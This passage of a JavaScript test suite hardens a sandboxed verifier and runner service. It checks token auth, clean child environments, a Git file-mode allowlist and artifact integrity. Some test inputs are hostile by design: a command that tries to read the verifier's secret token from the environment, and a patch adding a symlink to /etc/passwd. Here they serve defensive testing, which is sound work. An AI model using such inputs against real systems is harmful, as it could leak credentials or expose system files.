    process.env.SPOCK_VERIFIER_TOKEN = token;

    const mod = await import(`../runner/verifier.mjs?r4b06=${Date.now()}`);
    const srv = mod.createVerifierServer();
    await new Promise((r) => srv.listen(0, "127.0.0.1", r));
    const url = `http://127.0.0.1:${srv.address().port}`;
    const authHeaders = { authorization: `Bearer ${token}` };

    try {
      // GET /health stays unauthenticated
      const health = await fetch(`${url}/health`);
      assert.equal(health.status, 200);

      const tarBuf = Buffer.concat([makeTarFileEntry("a.txt", "hello\n"), Buffer.alloc(1024, 0)]);
      const tarHash = createHash("sha256").update(tarBuf).digest("hex");

      // Every /internal/* endpoint rejects missing, wrong, and wrong-length tokens with HTTP 401
      const unauthCalls = [
        () => fetch(`${url}/internal/artifacts/check`, { method: "POST", body: JSON.stringify({ hashes: [tarHash] }) }),
        () => fetch(`${url}/internal/artifacts/${tarHash}`, { method: "HEAD" }),
        () => fetch(`${url}/internal/artifacts/${tarHash}`, { method: "PUT", body: tarBuf }),
        () => fetch(`${url}/internal/verify`, { method: "POST", body: "{}" }),
        () => fetch(`${url}/internal/explore`, { method: "POST", body: "{}" }),
        () => fetch(`${url}/internal/artifacts/check`, {
          method: "POST",
          headers: { authorization: "Bearer wrong-token" },
          body: JSON.stringify({ hashes: [] }),
        }),
        () => fetch(`${url}/internal/artifacts/check`, {
          method: "POST",
          headers: { authorization: `Bearer ${"x".repeat(token.length)}` },
          body: JSON.stringify({ hashes: [] }),
        }),
        () => fetch(`${url}/internal/artifacts/check`, {
          method: "POST",
          headers: { authorization: `Basic ${token}` },
          body: JSON.stringify({ hashes: [] }),
        }),
      ];
      for (const call of unauthCalls) {
        const res = await call();
        assert.equal(res.status, 401, `expected 401 for unauthenticated /internal/* request, got ${res.status}`);
      }

      // Valid Bearer token succeeds across /internal/* endpoints
      const putRes = await fetch(`${url}/internal/artifacts/${tarHash}`, {
        method: "PUT",
        headers: authHeaders,
        body: tarBuf,
      });
      assert.equal(putRes.status, 200);

      const headRes = await fetch(`${url}/internal/artifacts/${tarHash}`, {
        method: "HEAD",
        headers: authHeaders,
      });
      assert.equal(headRes.status, 200);

      const checkRes = await fetch(`${url}/internal/artifacts/check`, {
        method: "POST",
        headers: { ...authHeaders, "content-type": "application/json" },
        body: JSON.stringify({ hashes: [tarHash] }),
      });
      assert.equal(checkRes.status, 200);

      // Untrusted run_cmd in /internal/explore must NOT inherit SPOCK_VERIFIER_TOKEN
      const exploreRes = await fetch(`${url}/internal/explore`, {
        method: "POST",
        headers: { ...authHeaders, "content-type": "application/json" },
        body: JSON.stringify({
          repo_artifact_hash: tarHash,
          action: "run_cmd",
          cmd: "printf '%s' \"${SPOCK_VERIFIER_TOKEN:-UNSET}\"",
        }),
      }).then((r) => r.json());
      assert.equal(exploreRes.ok, true);
      assert.equal(exploreRes.stdout, "UNSET");
    } finally {
      srv.closeAllConnections?.();
      await new Promise((r) => srv.close(r));
      for (const [k, v] of Object.entries(prevEnv)) {
        if (v === undefined) delete process.env[k];
        else process.env[k] = v;
      }
      rmSync(tmp, { recursive: true, force: true });
    }
  });

  it("R4-B-07: includes /run/lock in SANDBOX_SHARED_TMP_DIRS and chmod 0755 /run/lock in Dockerfile.verifier", async () => {
    const tmp = mkdtempSync(join(tmpdir(), "spock-r4-b07-"));
    const prevEnv = {
      SPOCK_ARTIFACT_DIR: process.env.SPOCK_ARTIFACT_DIR,
      SPOCK_WORK_DIR: process.env.SPOCK_WORK_DIR,
      SPOCK_CTRL_DIR: process.env.SPOCK_CTRL_DIR,
    };
    process.env.SPOCK_ARTIFACT_DIR = join(tmp, "artifacts");
    process.env.SPOCK_WORK_DIR = join(tmp, "work");
    process.env.SPOCK_CTRL_DIR = join(tmp, "ctrl");
    try {
      const mod = await import(`../runner/verifier.mjs?r4b07=${Date.now()}`);
      assert.ok(
        Array.isArray(mod.SANDBOX_SHARED_TMP_DIRS) && mod.SANDBOX_SHARED_TMP_DIRS.includes("/run/lock"),
        `expected /run/lock in SANDBOX_SHARED_TMP_DIRS, got ${JSON.stringify(mod.SANDBOX_SHARED_TMP_DIRS)}`,
      );
      const cloudDir = resolve(import.meta.dirname, "..");
      const verifierDf = readFileSync(join(cloudDir, "Dockerfile.verifier"), "utf8");
      assert.match(verifierDf, /chmod 0755 \/run\/lock/);
    } finally {
      for (const [k, v] of Object.entries(prevEnv)) {
        if (v === undefined) delete process.env[k];
        else process.env[k] = v;
      }
      rmSync(tmp, { recursive: true, force: true });
    }
  });

  it("R4-B-08: enforces 100644/100755 regular-file mode allowlist in checkPatchesDefenseInDepth and verifyStagedFiles, rejecting 160000 gitlinks and 120000 symlinks", async () => {
    const tmp = mkdtempSync(join(tmpdir(), "spock-r4-b08-"));
    const prevEnv = {
      SPOCK_ARTIFACT_DIR: process.env.SPOCK_ARTIFACT_DIR,
      SPOCK_WORK_DIR: process.env.SPOCK_WORK_DIR,
      SPOCK_CTRL_DIR: process.env.SPOCK_CTRL_DIR,
      SPOCK_VERIFIER_TOKEN: process.env.SPOCK_VERIFIER_TOKEN,
    };
    process.env.SPOCK_ARTIFACT_DIR = join(tmp, "artifacts");
    process.env.SPOCK_WORK_DIR = join(tmp, "work");
    process.env.SPOCK_CTRL_DIR = join(tmp, "ctrl");
    delete process.env.SPOCK_VERIFIER_TOKEN;

    const mod = await import(`../runner/verifier.mjs?r4b08=${Date.now()}`);
    const srv = mod.createVerifierServer();
    await new Promise((r) => srv.listen(0, "127.0.0.1", r));
    const url = `http://127.0.0.1:${srv.address().port}`;

    try {
      const tarBuf = Buffer.concat([makeTarFileEntry("app.py", "x = 1\n"), Buffer.alloc(1024, 0)]);
      const repoHash = createHash("sha256").update(tarBuf).digest("hex");
      const put = await fetch(`${url}/internal/artifacts/${repoHash}`, { method: "PUT", body: tarBuf });
      assert.equal(put.status, 200);

      const validRepro = `diff --git a/tests/test_app.py b/tests/test_app.py
new file mode 100644
--- /dev/null
+++ b/tests/test_app.py
@@ -0,0 +1,2 @@
+import app
+assert app.x == 2
`;
      const validFix = `diff --git a/app.py b/app.py
--- a/app.py
+++ b/app.py
@@ -1 +1 @@
-x = 1
+x = 2
`;

      const badModePatches = [
        // 160000 gitlink / submodule
        `diff --git a/submod b/submod
new file mode 160000
index 0000000..${"1".repeat(40)}
--- /dev/null
+++ b/submod
@@ -0,0 +1 @@
+Subproject commit ${"1".repeat(40)}
`,
        // 120000 symlink
        `diff --git a/link.py b/link.py
new file mode 120000
--- /dev/null
+++ b/link.py
@@ -0,0 +1 @@
+/etc/passwd
`,
        // old mode / new mode 160000
        `diff --git a/app.py b/app.py
old mode 100644
new mode 160000
--- a/app.py
+++ b/app.py
@@ -1 +1 @@
-x = 1
+x = 2
`,
        // index header with 160000
        `diff --git a/app.py b/app.py
index 1234567..89abcdef 160000
--- a/app.py
+++ b/app.py
@@ -1 +1 @@
-x = 1
+x = 2
`,
      ];

      for (const badFix of badModePatches) {
        const res = await fetch(`${url}/internal/verify`, {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({
            repo_artifact_hash: repoHash,
            bug_slug: "mode-allowlist-check",
            repro_patch: validRepro,
            fix_patch: badFix,
            repro_cmd: "PYTHONPATH=. python3 tests/test_app.py",
          }),
        });
        assert.equal(res.status, 400, `expected 400 for disallowed mode patch, got ${res.status}`);
      }

      // Executable regular file (100755) + regular file (100644) still pass
      const execRepro = `diff --git a/tests/test_exec.py b/tests/test_exec.py
new file mode 100755
--- /dev/null
+++ b/tests/test_exec.py
@@ -0,0 +1,2 @@
+import app
+assert app.x == 2
`;
      const okRes = await fetch(`${url}/internal/verify`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          repo_artifact_hash: repoHash,
          bug_slug: "mode-allowlist-ok",
          repro_patch: execRepro,
          fix_patch: validFix,
          repro_cmd: "PYTHONPATH=. python3 tests/test_exec.py",
        }),
      }).then((r) => r.json());
      assert.equal(okRes.verified, true, JSON.stringify(okRes));

      // Verify verifyStagedFiles uses the allowlist (not a 120000 denylist)
      const verifierSrc = readFileSync(resolve(import.meta.dirname, "../runner/verifier.mjs"), "utf8");
      assert.match(verifierSrc, /ALLOWED_GIT_FILE_MODES\s*=\s*new Set\(\["100644",\s*"100755"\]\)/);
      assert.doesNotMatch(verifierSrc, /line\.startsWith\("120000 "\)/);
    } finally {
      srv.closeAllConnections?.();
      await new Promise((r) => srv.close(r));
      for (const [k, v] of Object.entries(prevEnv)) {
        if (v === undefined) delete process.env[k];
        else process.env[k] = v;
      }
      rmSync(tmp, { recursive: true, force: true });
    }
  });
});

describe("R4-B-09/10/11: runner SPOCK_DST_DISABLE_HOST_FLAGS, Dockerfile sandbox user, Bearer auth, clean child env, artifact SHA-256 re-verification, and cwasm actualWasmHash + SPOCK_CWASM_SHA256", () => {
  it("R4-B-10: hardens cloud/Dockerfile with two-user sandbox (10003), 0700 cache dirs, 0711 jobs dir, and 0755 /run/lock", () => {
    const cloudDir = resolve(import.meta.dirname, "..");
    const runnerDf = readFileSync(join(cloudDir, "Dockerfile"), "utf8");
    assert.match(runnerDf, /groupadd --system --gid 10003 sandbox/);
    assert.match(runnerDf, /useradd --system --uid 10003 --gid 10003 --no-create-home --home-dir \/nonexistent sandbox/);
    assert.match(
      runnerDf,
      /chmod 0700 \/var\/cache\/spock-artifacts \/var\/cache\/spock-snapshots \/var\/cache\/spock-snapshots\/\.cwasm-trusted/,
    );
    assert.match(runnerDf, /chmod 0711 \/tmp\/spock-jobs/);
    assert.match(runnerDf, /chmod 0755 \/run\/lock/);
    assert.match(runnerDf, /SPOCK_SANDBOX_UID=10003/);
    assert.match(runnerDf, /SPOCK_SANDBOX_GID=10003/);
  });

  it("R4-B-09/10/11: sets SPOCK_DST_DISABLE_HOST_FLAGS=1, enforces Bearer auth, strips SPOCK_RUNNER_TOKEN from children, re-verifies artifact SHA-256, and binds actualWasmHash + SPOCK_CWASM_SHA256", async () => {
    const tmp = mkdtempSync(join(tmpdir(), "spock-r4-runner-"));
    const recordedEnvFile = join(tmp, "recorded-env.json");
    const mockSpock = join(tmp, "mock-spock");
    const mockDst = join(tmp, "mock-dst");

    writeFileSync(
      mockSpock,
      `#!/usr/bin/env node
const fs = require("node:fs");
if (process.argv.includes("--version")) { console.log("spock mock"); process.exit(0); }
fs.writeFileSync(${JSON.stringify(recordedEnvFile)}, JSON.stringify({
  argv: process.argv.slice(2),
  SPOCK_DST_DISABLE_HOST_FLAGS: process.env.SPOCK_DST_DISABLE_HOST_FLAGS ?? null,
  SPOCK_CWASM_FILE: process.env.SPOCK_CWASM_FILE ?? null,
  SPOCK_CWASM_SHA256: process.env.SPOCK_CWASM_SHA256 ?? null,
  SPOCK_RUNNER_TOKEN: process.env.SPOCK_RUNNER_TOKEN ?? null,
  HOME: process.env.HOME ?? null,
  TMPDIR: process.env.TMPDIR ?? null,
}));
if (process.argv[2] === "test") {
  console.log(JSON.stringify([{ name: "t1", passed: true, actual: "ok", expected: "ok" }]));
} else {
  console.log(JSON.stringify({ ok: true }));
}
`,
      { mode: 0o755 },
    );

    writeFileSync(
      mockDst,
      `#!/usr/bin/env node
const fs = require("node:fs");
const args = process.argv.slice(2);
if (args[0] === "--precompile") {
  fs.writeFileSync(args[2], Buffer.from("PRECOMPILED_NATIVE_BLOB"));
  console.log(JSON.stringify({ kind: "cwasm", cwasm_bytes: 23 }));
} else {
  process.exit(2);
}
`,
      { mode: 0o755 },
    );

    const prevEnv = {
      SPOCK_BIN: process.env.SPOCK_BIN,
      SPOCK_DST_WASM_BIN: process.env.SPOCK_DST_WASM_BIN,
      SPOCK_ARTIFACT_DIR: process.env.SPOCK_ARTIFACT_DIR,
      SPOCK_SNAPSHOT_DIR: process.env.SPOCK_SNAPSHOT_DIR,
      SPOCK_CWASM_DIR: process.env.SPOCK_CWASM_DIR,
      SPOCK_WORK_DIR: process.env.SPOCK_WORK_DIR,
      SPOCK_RUNNER_TOKEN: process.env.SPOCK_RUNNER_TOKEN,
    };
    const token = "runner-secret-bearer-token-a1b2c3d4";
    const artDir = join(tmp, "artifacts");
    const cwasmDir = join(tmp, "cwasm-trusted");
    const workDir = join(tmp, "work");
    process.env.SPOCK_BIN = mockSpock;
    process.env.SPOCK_DST_WASM_BIN = mockDst;
    process.env.SPOCK_ARTIFACT_DIR = artDir;
    process.env.SPOCK_SNAPSHOT_DIR = join(tmp, "snapshots");
    process.env.SPOCK_CWASM_DIR = cwasmDir;
    process.env.SPOCK_WORK_DIR = workDir;
    process.env.SPOCK_RUNNER_TOKEN = token;

    const mod = await import(`../runner/server.mjs?r4b09=${Date.now()}`);
    const srv = mod.createRunnerServer();
    await new Promise((r) => srv.listen(0, "127.0.0.1", r));
    const url = `http://127.0.0.1:${srv.address().port}`;
    const authHeaders = { authorization: `Bearer ${token}` };

    const putBlob = async (buf) => {
      const hash = createHash("sha256").update(buf).digest("hex");
      const r = await fetch(`${url}/internal/artifacts/${hash}`, {
        method: "PUT",
        headers: authHeaders,
        body: buf,
      });
      assert.equal(r.status, 200);
      return hash;
    };

    try {
      // R4-B-10: /health is unauthenticated; every /internal/* endpoint requires valid Bearer token
      assert.equal((await fetch(`${url}/health`)).status, 200);
      const specBuf = Buffer.from("model M { init = S::init; next = S::next; }\n");
      const specHash = createHash("sha256").update(specBuf).digest("hex");
      for (const [method, path] of [
        ["POST", "/internal/artifacts/check"],
        ["HEAD", `/internal/artifacts/${specHash}`],
        ["PUT", `/internal/artifacts/${specHash}`],
        ["POST", "/internal/snapshots/check"],
        ["POST", "/internal/snapshots/capture"],
        ["POST", "/internal/cwasm/check"],
        ["HEAD", "/internal/cwasm/cwasm-1"],
        ["PUT", "/internal/cwasm/cwasm-1"],
        ["HEAD", "/internal/snapshots/snap-1"],
        ["PUT", "/internal/snapshots/snap-1"],
        ["POST", "/internal/test"],
        ["POST", "/internal/check"],
        ["POST", "/internal/prove"],
      ]) {
        const res = await fetch(`${url}${path}`, { method });
        assert.equal(res.status, 401, `expected 401 on ${method} ${path} without auth`);
        const badRes = await fetch(`${url}${path}`, {
          method,
          headers: { authorization: "Bearer wrong-runner-token" },
        });
        assert.equal(badRes.status, 401, `expected 401 on ${method} ${path} with wrong token`);
      }

      await putBlob(specBuf);
      const wasmBytes = Buffer.from([0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00]);
      const actualWasmHash = await putBlob(wasmBytes);
      const wrongWasmHash = "f".repeat(64);

      // R4-B-11: capture with disagreeing body.wasm_hash MUST reject with HTTP 400
      const mismatchCap = await fetch(`${url}/internal/snapshots/capture`, {
        method: "POST",
        headers: { ...authHeaders, "content-type": "application/json" },
        body: JSON.stringify({
          kind: "cwasm",
          files: [{ path: "app.wasm", hash: actualWasmHash }],
          wasm_path: "app.wasm",
          wasm_hash: wrongWasmHash,
        }),
      });
      assert.equal(mismatchCap.status, 400, "mismatched body.wasm_hash must return HTTP 400");

      // R4-B-11: capture WITHOUT body.wasm_hash MUST compute actualWasmHash for canonical key & metadata
      const okCap = await fetch(`${url}/internal/snapshots/capture`, {
        method: "POST",
        headers: { ...authHeaders, "content-type": "application/json" },
        body: JSON.stringify({
          kind: "cwasm",
          files: [{ path: "app.wasm", hash: actualWasmHash }],
          wasm_path: "app.wasm",
        }),
      });
      assert.equal(okCap.status, 200);
      const canonicalId = `cwasm-${actualWasmHash.slice(0, 32)}`;
      assert.equal(okCap.headers.get("x-spock-cwasm-id"), canonicalId);
      const cwasmMeta = JSON.parse(readFileSync(join(cwasmDir, `${canonicalId}.meta.json`), "utf8"));
      assert.equal(cwasmMeta.wasm_hash, actualWasmHash);

      // R4-B-09 & R4-B-10 & R4-B-11: handleTest sets SPOCK_DST_DISABLE_HOST_FLAGS=1, SPOCK_CWASM_SHA256=actualWasmHash,
      // clean per-job HOME/TMPDIR inside workDir, and NEVER leaks SPOCK_RUNNER_TOKEN
      const testRes = await fetch(`${url}/internal/test`, {
        method: "POST",
        headers: { ...authHeaders, "content-type": "application/json" },
        body: JSON.stringify({
          files: [{ path: "spec.spock", hash: specHash }],
          spec: "spec.spock",
          test_name: "t1",
          cwasm_snapshot_id: canonicalId,
        }),
      });
      assert.equal(testRes.status, 200);
      const env1 = JSON.parse(readFileSync(recordedEnvFile, "utf8"));
      assert.equal(env1.SPOCK_DST_DISABLE_HOST_FLAGS, "1", "R4-B-09: SPOCK_DST_DISABLE_HOST_FLAGS must be '1'");
      assert.equal(env1.SPOCK_CWASM_FILE, join(cwasmDir, canonicalId));
      assert.equal(env1.SPOCK_CWASM_SHA256, actualWasmHash, "R4-B-11: SPOCK_CWASM_SHA256 must match meta.wasm_hash");
      assert.equal(env1.SPOCK_RUNNER_TOKEN, null, "R4-B-10: SPOCK_RUNNER_TOKEN must never leak to child");
      assert.ok(env1.HOME && env1.HOME.startsWith(workDir), `expected per-job HOME under ${workDir}, got ${env1.HOME}`);
      assert.ok(env1.TMPDIR && env1.TMPDIR.startsWith(workDir), `expected per-job TMPDIR under ${workDir}, got ${env1.TMPDIR}`);

      // R4-B-11 & R5-B-03: PUT /internal/cwasm/:id WITHOUT x-spock-wasm-hash MUST reject with HTTP 400,
      // and even a legacy unhashed entry on disk must be treated as absent by readTrustedCwasmMeta / handleTest.
      const noHashPut = await fetch(`${url}/internal/cwasm/cwasm-missing-hash`, {
        method: "PUT",
        headers: authHeaders,
        body: Buffer.from("NO_WASM_HASH_BLOB"),
      });
      assert.equal(noHashPut.status, 400, "R5-B-03: PUT /internal/cwasm/:id without x-spock-wasm-hash must return 400");
      const legacyBlob = Buffer.from("NO_WASM_HASH_BLOB");
      writeFileSync(join(cwasmDir, "cwasm-missing-hash"), legacyBlob);
      writeFileSync(
        join(cwasmDir, "cwasm-missing-hash.meta.json"),
        JSON.stringify({
          precompiled: true,
          sha256: createHash("sha256").update(legacyBlob).digest("hex"),
          created_at: Date.now(),
        }),
      );
      const testNoHash = await fetch(`${url}/internal/test`, {
        method: "POST",
        headers: { ...authHeaders, "content-type": "application/json" },
        body: JSON.stringify({
          files: [{ path: "spec.spock", hash: specHash }],
          spec: "spec.spock",
          test_name: "t1",
          cwasm_snapshot_id: "cwasm-missing-hash",
        }),
      });
      assert.equal(testNoHash.status, 200);
      const envNoHash = JSON.parse(readFileSync(recordedEnvFile, "utf8"));
      assert.equal(envNoHash.SPOCK_CWASM_FILE, null, "R4-B-11/R5-B-03: must refuse SPOCK_CWASM_FILE when meta.wasm_hash is missing");
      assert.equal(envNoHash.SPOCK_CWASM_SHA256, null);

      // R4-B-10: Tampered cached artifact in ARTIFACT_DIR fails closed with HTTP 500 and evicts corrupt blob
      writeFileSync(join(artDir, specHash), Buffer.from("CORRUPTED_ARTIFACT_BYTES"));
      const tamperedCheck = await fetch(`${url}/internal/check`, {
        method: "POST",
        headers: { ...authHeaders, "content-type": "application/json" },
        body: JSON.stringify({
          files: [{ path: "spec.spock", hash: specHash }],
          paths: ["spec.spock"],
        }),
      });
      assert.equal(tamperedCheck.status, 500, "R4-B-10: tampered artifact must fail closed with 500");
      assert.equal(existsSync(join(artDir, specHash)), false, "R4-B-10: tampered artifact should be evicted");
    } finally {
      srv.closeAllConnections?.();
      await new Promise((r) => srv.close(r));
      for (const [k, v] of Object.entries(prevEnv)) {
        if (v === undefined) delete process.env[k];
        else process.env[k] = v;
      }
      rmSync(tmp, { recursive: true, force: true });
    }
  });
});

describe("R4-B-12: Tier-1 spock_dst net/vfs/clock parity & /dev/spock_* promotion", () => {
  it("enforces net_send return 1/0, 2-arg net_partition, drop/duplicate/reorder faults, vfs_inject_write_err(countdown), clock parity, and /dev/spock_* ENOSYS promotion", async () => {
    // Extract createWasiRuntime from TIER1_DST_HARNESS_JS and test every syscall against a real WebAssembly.Memory!
    const nodeCryptoMod = await import("node:crypto");
    const prefixEnd = TIER1_DST_HARNESS_JS.indexOf("let warmSnap = null;");
    assert.ok(prefixEnd > 0);
    const runtimeBody = TIER1_DST_HARNESS_JS
      .slice(0, prefixEnd)
      .replace(/^import targetModule from "\.\/target\.wasm";\s*$/m, "")
      .replace(/^import spockWasmModule from "\.\/spock_wasm_bg\.wasm";\s*$/m, "")
      .replace(/^import \{ initSync, trace as spockTrace \} from "\.\/spock\.js";\s*$/m, "")
      .replace(/^import nodeCrypto from "node:crypto";\s*$/m, "") +
      "\nreturn { createWasiRuntime, wasmCanReuseInPlace };";
    const { createWasiRuntime } = new Function("nodeCrypto", runtimeBody)(nodeCryptoMod.default ?? nodeCryptoMod);

    const makeRt = (seed, faultsObj = {}) => {
      const rt = createWasiRuntime(seed, 10, [], JSON.stringify(faultsObj), null);
      rt.state.memory = new WebAssembly.Memory({ initial: 1 });
      return rt;
    };

    // 1. Virtual clock parity: clock_time_get MUST NOT increment virtualNs, clock_res_get = 1000n, sched_yield += 1000n
    {
      const rt = makeRt(1);
      const { wasi_snapshot_preview1: wasi } = rt.imports;
      const dv = new DataView(rt.state.memory.buffer);
      assert.equal(wasi.clock_res_get(0, 0), 0);
      assert.equal(dv.getBigUint64(0, true), 1000n, "clock_res_get must return 1000n");
      assert.equal(wasi.clock_time_get(1, 0n, 8), 0);
      const t1 = dv.getBigUint64(8, true);
      assert.equal(wasi.clock_time_get(1, 0n, 16), 0);
      const t2 = dv.getBigUint64(16, true);
      assert.equal(t1, t2, "clock_time_get must NOT increment state.virtualNs");
      assert.equal(wasi.sched_yield(), 0);
      assert.equal(wasi.clock_time_get(1, 0n, 24), 0);
      const t3 = dv.getBigUint64(24, true);
      assert.equal(t3 - t2, 1000n, "sched_yield must add 1000n to state.virtualNs");
    }

    // 2. net_send returns 1=enqueued / 0=dropped, 2-arg net_partition(node, isolated), drop/duplicate/reorder faults
    {
      const rt = makeRt(42, {});
      const { spock_dst: ext } = rt.imports;
      const u8 = new Uint8Array(rt.state.memory.buffer);
      u8.set(Buffer.from("hello"), 64);

      assert.equal(ext.net_send(1, 2, 64, 5), 1, "enqueued packet must return 1");
      assert.equal(ext.net_pending(2), 1);

      // Isolate node 2 via 2-arg net_partition(node, isolated)
      ext.net_partition(2, 1);
      assert.equal(ext.net_send(1, 2, 64, 5), 0, "send to isolated node must return 0");
      assert.equal(ext.net_send(2, 3, 64, 5), 0, "send from isolated node must return 0");
      assert.equal(ext.net_send(1, 3, 64, 5), 1, "unisolated nodes still communicate");

      // Un-isolate node 2
      ext.net_partition(2, 0);
      assert.equal(ext.net_send(1, 2, 64, 5), 1, "send after heal must return 1");

      // faults.drop = 100 -> always dropped (returns 0)
      const rtDrop = makeRt(7, { drop: 100 });
      new Uint8Array(rtDrop.state.memory.buffer).set(Buffer.from("pkt"), 64);
      assert.equal(rtDrop.imports.spock_dst.net_send(1, 2, 64, 3), 0);
      assert.equal(rtDrop.imports.spock_dst.net_pending(2), 0);

      // faults.duplicate = 100 -> queues 2 copies
      const rtDup = makeRt(7, { duplicate: 100 });
      new Uint8Array(rtDup.state.memory.buffer).set(Buffer.from("dup"), 64);
      assert.equal(rtDup.imports.spock_dst.net_send(1, 2, 64, 3), 1);
      assert.equal(rtDup.imports.spock_dst.net_pending(2), 2);

      // faults.reorder = 100 -> deterministic out-of-order delivery across multiple packets
      const rtReorder = makeRt(123, { reorder: 100 });
      const u8r = new Uint8Array(rtReorder.state.memory.buffer);
      for (let i = 0; i < 8; i++) {
        u8r[64 + i] = 65 + i; // A..H
        assert.equal(rtReorder.imports.spock_dst.net_send(1, 2, 64 + i, 1), 1);
      }
      const received = [];
      while (rtReorder.imports.spock_dst.net_pending(2) > 0) {
        const n = rtReorder.imports.spock_dst.net_recv(2, 128, 132, 8);
        assert.equal(n, 1);
        received.push(String.fromCharCode(u8r[132]));
      }
      assert.notEqual(received.join(""), "ABCDEFGH", "reorder=100 should deterministically reorder packets");
      assert.equal(received.slice().sort().join(""), "ABCDEFGH");
    }

    // 3. vfs_inject_write_err(countdown): countdown=2 -> 2 writes ok, 3rd returns EIO(29), 4th ok; countdown=-1 clears
    {
      const rt = makeRt(1);
      const { wasi_snapshot_preview1: wasi, spock_dst: ext } = rt.imports;
      const u8 = new Uint8Array(rt.state.memory.buffer);
      const dv = new DataView(rt.state.memory.buffer);
      const pathBytes = Buffer.from("wal.log");
      u8.set(pathBytes, 0);
      // oflags = CREAT (1)
      assert.equal(wasi.path_open(3, 0, 0, pathBytes.length, 1, 0n, 0n, 0, 64), 0);
      const fd = dv.getUint32(64, true);
      u8.set(Buffer.from("x"), 100);
      dv.setUint32(128, 100, true); // iov.buf
      dv.setUint32(132, 1, true);   // iov.len

      ext.vfs_inject_write_err(2);
      assert.equal(wasi.fd_write(fd, 128, 1, 140), 0, "write 1 (countdown 2->1) succeeds");
      assert.equal(wasi.fd_write(fd, 128, 1, 140), 0, "write 2 (countdown 1->0) succeeds");
      assert.equal(wasi.fd_write(fd, 128, 1, 140), 29, "write 3 (countdown 0) fails with EIO");
      assert.equal(wasi.fd_write(fd, 128, 1, 140), 0, "write 4 after EIO succeeds");

      // Clearing countdown with negative value cancels failure
      ext.vfs_inject_write_err(0);
      ext.vfs_inject_write_err(-1);
      assert.equal(wasi.fd_write(fd, 128, 1, 140), 0, "countdown < 0 must clear pending EIO");
    }

    // 4. path_open intercepts /dev/spock_ctl, /dev/spock_sqlite, /dev/spock_seed with ENOSYS + enosysHit
    for (const devPath of ["/dev/spock_ctl", "/dev/spock_sqlite", "/dev/spock_seed"]) {
      const rt = makeRt(1);
      const { wasi_snapshot_preview1: wasi } = rt.imports;
      const u8 = new Uint8Array(rt.state.memory.buffer);
      const pBytes = Buffer.from(devPath);
      u8.set(pBytes, 0);
      assert.equal(wasi.path_open(3, 0, 0, pBytes.length, 0, 0n, 0n, 0, 64), 52, `${devPath} must return ENOSYS`);
      assert.ok(rt.state.enosysHit && rt.state.enosysHit.includes(devPath), `expected enosysHit for ${devPath}`);
    }
  });
});

describe("R4-B-13: Tier-1 wasmCanReuseInPlace inspector, WasiExit(0) invalidation, post-boot clock restore, and steps in configKey", () => {
  it("wasmCanReuseInPlace accepts clean modules and rejects non-exported mutable globals, tables, multi-memory, and passive data segments", () => {
    // Clean module: 1 memory, 1 exported mutable global, 1 non-exported immutable global, 1 active data segment (flag 0)
    const cleanWasm = buildMinimalWasm([
      wasmSection(5, [0x01, 0x00, 0x01]), // 1 memory min=1
      wasmSection(6, [
        0x02,
        0x7f, 0x01, 0x41, 0x00, 0x0b, // global 0: mut i32 = 0 (exported)
        0x7f, 0x00, 0x41, 0x01, 0x0b, // global 1: const i32 = 1 (not exported)
      ]),
      wasmSection(7, [
        0x02,
        ...wasmStr("memory"), 0x02, 0x00,
        ...wasmStr("g0"), 0x03, 0x00,
      ]),
      wasmSection(11, [0x01, 0x00, 0x41, 0x00, 0x0b, 0x01, 0x42]), // active data seg (flag 0)
    ]);
    assert.equal(wasmCanReuseInPlace(cleanWasm), true);

    // Non-exported mutable global -> false
    const hiddenMutGlobalWasm = buildMinimalWasm([
      wasmSection(5, [0x01, 0x00, 0x01]),
      wasmSection(6, [0x01, 0x7f, 0x01, 0x41, 0x00, 0x0b]),
      wasmSection(7, [0x01, ...wasmStr("memory"), 0x02, 0x00]),
    ]);
    assert.equal(wasmCanReuseInPlace(hiddenMutGlobalWasm), false);

    // Table present (section 4) -> false
    const tableWasm = buildMinimalWasm([
      wasmSection(4, [0x01, 0x70, 0x00, 0x01]),
      wasmSection(5, [0x01, 0x00, 0x01]),
    ]);
    assert.equal(wasmCanReuseInPlace(tableWasm), false);

    // Multi-memory (section 5 count=2) -> false
    const multiMemWasm = buildMinimalWasm([
      wasmSection(5, [0x02, 0x00, 0x01, 0x00, 0x01]),
    ]);
    assert.equal(wasmCanReuseInPlace(multiMemWasm), false);

    // Passive data segment (section 11 flag=1) -> false
    const passiveDataWasm = buildMinimalWasm([
      wasmSection(5, [0x01, 0x00, 0x01]),
      wasmSection(11, [0x01, 0x01, 0x02, 0xde, 0xad]),
    ]);
    assert.equal(wasmCanReuseInPlace(passiveDataWasm), false);
  });

  it("re-instantiates cleanly per seed when non-exported mutable globals exist, restores post-boot virtualNs/wallOffsetNs, invalidates warmSnap on WasiExit(0), and includes steps in configKey", async () => {
    // 1. Real WASM module with a NON-EXPORTED mutable global `g0` incremented on every `spock_run(seed, steps)`.
    //    `spock_run` writes `g0` as an ASCII digit ('0' + g0) to stdout via fd_write(1, ...), then increments `g0`.
    //    If warmSnap reused the instance in-place, seed 0 would print "0" and seed 1 would leak and print "1"!
    //    With R4-B-13, wasmCanReuseInPlace returns false so BOTH seed 0 and seed 1 print "0".
    const leakTestWasm = buildMinimalWasm([
      // Type 0: (i32, i32, i32, i32) -> i32  (fd_write)
      // Type 1: (i64, i64) -> ()             (spock_run)
      wasmSection(1, [
        0x02,
        0x60, 0x04, 0x7f, 0x7f, 0x7f, 0x7f, 0x01, 0x7f,
        0x60, 0x02, 0x7e, 0x7e, 0x00,
      ]),
      // Import 0: wasi_snapshot_preview1.fd_write : type 0
      wasmSection(2, [
        0x01,
        ...wasmStr("wasi_snapshot_preview1"), ...wasmStr("fd_write"), 0x00, 0x00,
      ]),
      // Func 1: spock_run : type 1
      wasmSection(3, [0x01, 0x01]),
      // Memory 0: 1 page
      wasmSection(5, [0x01, 0x00, 0x01]),
      // Global 0: NON-EXPORTED mutable i32 = 0
      wasmSection(6, [0x01, 0x7f, 0x01, 0x41, 0x00, 0x0b]),
      // Exports: memory, spock_run
      wasmSection(7, [
        0x02,
        ...wasmStr("memory"), 0x02, 0x00,
        ...wasmStr("spock_run"), 0x00, 0x01,
      ]),
      // Code for spock_run:
      //   mem[0] = 48 + global.get 0
      //   mem[16..20] = 0 (iov.buf), mem[20..24] = 1 (iov.len)
      //   fd_write(1, 16, 1, 32)
      //   global.set 0 (global.get 0 + 1)
